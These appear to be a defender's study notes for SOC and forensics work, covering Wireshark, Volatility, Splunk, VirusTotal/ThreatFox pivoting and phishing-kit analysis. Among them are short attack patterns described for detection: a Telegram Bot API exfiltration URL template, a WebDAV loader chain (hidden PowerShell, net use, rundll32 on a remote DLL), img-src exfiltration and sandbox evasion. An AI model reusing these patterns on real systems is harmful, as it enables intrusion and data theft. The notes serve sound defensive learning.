# SOC / Forensics notes

## Wireshark (PCAP)
- http                         # display filter: show only HTTP traffic
- Right-click packet -> Follow -> HTTP Stream   # read full request + response body
- File -> Export Objects -> HTTP               # save files transferred in the capture

## Malware triage
- 4D 5A = "MZ"                 # first bytes of every Windows PE / .exe
- CyberChef: Find/Replace (_ -> empty) -> From Hex -> SHA2-256   # rebuild a hidden exe + hash it
- Hash lengths (hex): MD5=32, SHA1=40, SHA256=64, SHA512=128
- LOLBin = legit signed Windows binary abused for stealthy execution (e.g. RegSvcs.exe)
- Process hollowing: inject malware into a trusted process so EDR sees a legit binary


## Threat intelligence
- IOC = Indicator of Compromise (hash, domain, IP, crypto wallet) — for blocking and threat hunting
- Read vendor reports (e.g. Kaspersky Securelist) to extract IOCs and TTPs
- VirusTotal: search a hash to get the file's size, names and detections
## Browser extension analysis
- manifest.json = extension passport; permissions reveal intent (cookies = session/auth theft)
- base64 via atob (decode) / btoa (encode) hides strings and URLs in JS
- covert exfiltration via an <img> element's src (browser auto-requests the URL with stolen data)
- theft via event listeners: submit (form credentials), keydown (keylogger)
- CryptoJS.AES.encrypt = AES encryption of stolen data before sending
- sandbox evasion: navigator.plugins.length === 0 disables it in automated environments
## Memory forensics (Volatility 3)
- pip3 install volatility3 ; export PATH="$PATH:$HOME/Library/Python/3.9/bin"
- vol -f dump.mem windows.info      # OS + kernel base address
- vol -f dump.mem windows.pstree    # process tree (parent/child) — spot the rogue child
- vol -f dump.mem windows.pslist    # processes with PID/PPID
- vol -f dump.mem windows.netscan   # network connections from memory (find C2 owner by PID)

## Wireshark (more)
- Statistics > Conversations > IPv4, sort by Packets   # find the top talker (scan/flood source)
- recon tool often shows in the HTTP User-Agent (e.g. Nmap Scripting Engine)

## Malware triage (more)
- strings file.exe | grep -i upx    # detect UPX packer (UPX0/UPX1/UPX! markers)
- IOC triage: most contacted domains are legit noise (Microsoft, cert CAs, CDNs); the C2 is the flagged one on a sketchy host
- persistence via Startup folder: C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\ auto-runs at login

## SIEM — Splunk / SPL
- SIEM = central searchable store of logs from everywhere (servers, firewalls, endpoints) for search, correlation, alerting
- index=<name>                 # which data store to search (e.g. index=_internal)
- |                            # pipe: feed results into the next command (like Linux pipes)
- ... | stats count by <field> # aggregate: count events per field value -> table
- ... | top <field>            # most common values + percentage
- ... | timechart count        # events over time -> spot spikes / anomalies
- Fields panel: Splunk auto-parses logs into fields (host, source, sourcetype)
## Splunk hunting — more SPL
- `... | top <field>`                 # ranking (IPs, paths, users)
- `... | stats count by <f1>, <f2>`   # two fields at once (clientip, status)
- Filter numeric field: `status>=400` # only errors
- Pivot: "what" (errors) -> "who" (IP that makes them)
- Loud != attacker; suspicious PATH beats volume
- `/somefile`: status 200 = leak, 404 = only probing
- Extract a field from raw text with rex:
  rex "from (?<src_ip>\d+\.\d+\.\d+\.\d+)" | top src_ip
- Brute force (SSH): many "Failed password", many "invalid user <name>"
- Success login line: "Accepted password"
- RFC1918 private (internal): 10.0.0.0/8, 172.16-31.x, 192.168.x
- Close brute-force case: cross-reference who-failed vs who-logged-in. No overlap = no compromise.
## Phishing kit analysis
- Signal vs noise: malicious kit = small handmade files hidden inside a big cloned legit framework. Check tiny odd files (small .php, /log folder).
- Fake wallet-connect page steals the seed phrase.
- Stealer is often a small PHP script.
- Exfil via Telegram Bot API:
  https://api.telegram.org/bot<TOKEN>/sendMessage?chat_id=<ID>&text=<data>
  needs: bot TOKEN + chat_id (both hardcoded in the script)
- Query a bot: curl https://api.telegram.org/bot<TOKEN>/getMe   (also /getUpdates)
- wc -l can be off by 1 if file has no trailing newline -> count what you see.
- IOCs decay: infra gets taken down (401/404 = dead token). Capture evidence live.
## Memory forensics — Volatility 3 (more)
- vol -f dump.dmp windows.pstree              # process tree, find the odd one
- vol -f dump.dmp windows.cmdline --pid <PID> # command line of a process
- vol -f dump.dmp windows.getsids --pid <PID> # which user a process runs as
- Read the Cmd column — it often shows the whole attack
- Malicious process = the one whose command line holds the attack logic, not helper children (net.exe, conhost)
- WebDAV loader pattern: powershell -windowstyle hidden ; net use \\IP@PORT\davwwwroot\ ; rundll32 \\...\x.dll,entry
- rundll32 = LOLBin -> MITRE T1218.011 (System Binary Proxy Execution: Rundll32)

## Threat intel — ThreatFox
- threatfox.abuse.ch = free IOC database (abuse.ch)
- search syntax: ioc:<indicator> (e.g. ioc:1.2.3.4), also malware:<family>, md5:/sha256:
- gives a clean malware-family label tied to an IOC (cleaner than VT aliases)
## Network forensics — Wireshark (more)
- File > Export Objects > HTTP = list every file sent over HTTP at once (host, name, type, size)
- Attacker IP = server that SERVES the file (not the client requesting)
- Legit noise: msftconnecttest.com (Win connectivity), ocsp.digicert.com (cert check)
- Disguised file: name .php but Content-Type octet-stream = a downloaded file, not a page
- User-Agent = fingerprint of the program making the request; fake old-IE UA (MSIE/Trident) = script/system tool, not a browser
- .js on Windows -> wscript.exe (Windows Script Host, LOLBin); .hta -> mshta.exe

## Hashing on macOS
- SHA: shasum -a 256 <file>   (also -a 1, -a 512)
- MD5: md5 <file>   (separate command; shasum can't do MD5)
- hash = unique file fingerprint; look up in VirusTotal / ThreatFox
- lengths: MD5=32, SHA1=40, SHA256=64; use the answer-format mask to disambiguate
## Threat Intelligence — hash pivoting (VirusTotal / MalwareBazaar / ThreatFox / Malpedia)

Goal: from one hash, build an IOC picture for the IR team.

1. Get the hash
   - SHA256 is the default (64 hex chars). shasum -a 256 <file> ; md5 <file>.
   - Sanity check: a real malware sample must be flagged by MANY vendors. 0/60 + tiny text file = you hashed the wrong thing (e.g. a FileHash.txt that only CONTAINS the hash).

2. VirusTotal (virustotal.com) — search by hash, do NOT upload the sample
   - DETECTION: per-vendor verdicts (Microsoft category, etc.).
   - DETAILS: names, size, dates, Imports (DLLs). Privilege-escalation DLL = the token/privilege one (ADVAPI32 handles AdjustTokenPrivileges).
   - BEHAVIOR / RELATIONS: resolved domains (connectivity-check domain), contacted IPs + ports, MITRE ATT&CK map.
   - Find C2 in a big IP list: filter by the Detections column (non-zero = suspicious); benign = cloud/CDN ASNs (MS 8075, Google 15169, Akamai 20940/16625, FB 32934) and 192.168.x.

3. MalwareBazaar (bazaar.abuse.ch) — website search
   - Syntax type:value, e.g. sha256:<hash>. "Wrong search term" = fix the syntax.
   - Sample page lists YARA rules + authors.

4. ThreatFox (threatfox.abuse.ch) — ioc:<ip/domain> -> malware family for an IOC.

5. Malpedia — family page -> "aka" aliases.

MITRE: T1005 = Data from Local System (Collection). ID = T + digits, no dash.
